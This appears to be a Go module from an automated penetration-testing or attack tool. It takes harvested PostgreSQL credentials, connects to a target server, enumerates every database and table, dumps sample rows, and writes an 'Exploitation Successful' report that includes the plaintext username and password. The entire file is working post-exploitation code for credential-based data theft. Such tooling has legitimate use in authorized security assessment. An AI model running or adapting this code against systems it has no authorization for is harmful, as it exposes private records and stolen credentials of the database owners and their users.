package worker

import (
	"context"
	"fmt"
	"strings"
	"time"

	"github.com/jackc/pgx/v5"
)

// pgDumpResult contains the results of a PostgreSQL exploitation attempt
type pgDumpResult struct {
	Success      bool
	Server       string
	User         string
	Password     string
	Database     string
	Databases    []string
	Tables       []string
	RowsDumped   int64
	SampleData   map[string][]map[string]interface{}
	Error        string
	StartedAt    time.Time
	CompletedAt  time.Time
}

// runPgDump attempts to connect to PostgreSQL using discovered credentials
// and extract information. It goes beyond just checking if credentials work
// (which credprobe does) and actually retrieves data to demonstrate impact.
func runPgDump(ctx context.Context, target, user, pass string) *pgDumpResult {
	result := &pgDumpResult{
		Server:      target,
		User:        user,
		Password:    pass,
		StartedAt:   time.Now(),
		SampleData:  make(map[string][]map[string]interface{}),
	}

	defer func() {
		result.CompletedAt = time.Now()
	}()

	// Try to connect to PostgreSQL
	dsn := fmt.Sprintf("postgres://%s:%s@%s:5432/postgres?sslmode=prefer&connect_timeout=5",
		user, pass, target)

	conn, err := pgx.Connect(ctx, dsn)
	if err != nil {
		result.Error = fmt.Sprintf("Connection failed: %v", err)
		return result
	}
	defer conn.Close(ctx)

	// Connection succeeded
	result.Success = true

	// Get list of databases
	databases, err := getDatabases(ctx, conn)
	if err != nil {
		result.Error = fmt.Sprintf("Failed to list databases: %v", err)
		return result
	}
	result.Databases = databases

	// For each database, get tables and sample data
	for _, db := range databases {
		// Skip template databases
		if db == "template0" || db == "template1" {
			continue
		}

		// Connect to this database
		dbConn, err := pgx.Connect(ctx, fmt.Sprintf("postgres://%s:%s@%s:5432/%s?sslmode=prefer&connect_timeout=5",
			user, pass, target, db))
		if err != nil {
			continue
		}

		// Get tables
		tables, err := getTables(ctx, dbConn)
		if err != nil {
			dbConn.Close(ctx)
			continue
		}
		result.Tables = append(result.Tables, tables...)

		// Get sample data from first few tables
		for i, table := range tables {
			if i >= 3 { // Limit to 3 tables per database
				break
			}
			sample, err := getSampleData(ctx, dbConn, table, 5)
			if err != nil {
				continue
			}
			if len(sample) > 0 {
				result.SampleData[fmt.Sprintf("%s.%s", db, table)] = sample
				result.RowsDumped += int64(len(sample))
			}
		}

		dbConn.Close(ctx)
	}

	return result
}

// getDatabases retrieves the list of databases
func getDatabases(ctx context.Context, conn *pgx.Conn) ([]string, error) {
	rows, err := conn.Query(ctx, "SELECT datname FROM pg_database WHERE datistemplate = false")
	if err != nil {
		return nil, err
	}
	defer rows.Close()

	var databases []string
	for rows.Next() {
		var db string
		if err := rows.Scan(&db); err != nil {
			return nil, err
		}
		databases = append(databases, db)
	}

	return databases, nil
}

// getTables retrieves the list of tables in a database
func getTables(ctx context.Context, conn *pgx.Conn) ([]string, error) {
	rows, err := conn.Query(ctx, `
		SELECT table_name 
		FROM information_schema.tables 
		WHERE table_schema = 'public'
	`)
	if err != nil {
		return nil, err
	}
	defer rows.Close()

	var tables []string
	for rows.Next() {
		var table string
		if err := rows.Scan(&table); err != nil {
			return nil, err
		}
		tables = append(tables, table)
	}

	return tables, nil
}

// getSampleData retrieves a few rows from a table
func getSampleData(ctx context.Context, conn *pgx.Conn, table string, limit int) ([]map[string]interface{}, error) {
	query := fmt.Sprintf("SELECT * FROM %s LIMIT %d", table, limit)
	rows, err := conn.Query(ctx, query)
	if err != nil {
		return nil, err
	}
	defer rows.Close()

	// Get column names
	fieldDescriptions := rows.FieldDescriptions()
	var columns []string
	for _, fd := range fieldDescriptions {
		columns = append(columns, string(fd.Name))
	}

	var results []map[string]interface{}
	for rows.Next() {
		values, err := rows.Values()
		if err != nil {
			return nil, err
		}

		row := make(map[string]interface{})
		for i, col := range columns {
			row[col] = values[i]
		}
		results = append(results, row)
	}

	return results, nil
}

// formatPgDumpOutput formats the pgdump result for storage in the knowledge graph
func formatPgDumpOutput(result *pgDumpResult) string {
	if !result.Success {
		return fmt.Sprintf("PostgreSQL exploitation failed for %s: %s", result.Server, result.Error)
	}

	var b strings.Builder
	b.WriteString(fmt.Sprintf("=== PostgreSQL Exploitation Successful ===\n"))
	b.WriteString(fmt.Sprintf("Server: %s\n", result.Server))
	b.WriteString(fmt.Sprintf("Credentials: %s:%s\n", result.User, result.Password))
	b.WriteString(fmt.Sprintf("\nDatabases found: %d\n", len(result.Databases)))
	for _, db := range result.Databases {
		b.WriteString(fmt.Sprintf("  - %s\n", db))
	}

	if len(result.Tables) > 0 {
		b.WriteString(fmt.Sprintf("\nTables found: %d\n", len(result.Tables)))
		for _, table := range result.Tables {
			b.WriteString(fmt.Sprintf("  - %s\n", table))
		}
	}

	if result.RowsDumped > 0 {
		b.WriteString(fmt.Sprintf("\nRows dumped: %d\n", result.RowsDumped))
		b.WriteString("\nSample Data:\n")
		for table, rows := range result.SampleData {
			b.WriteString(fmt.Sprintf("  %s:\n", table))
			for _, row := range rows {
				for col, val := range row {
					b.WriteString(fmt.Sprintf("    %s: %v\n", col, val))
				}
				b.WriteString("  ---\n")
			}
		}
	}

	b.WriteString(fmt.Sprintf("\nCompleted in %v\n", result.CompletedAt.Sub(result.StartedAt)))
	return b.String()
}
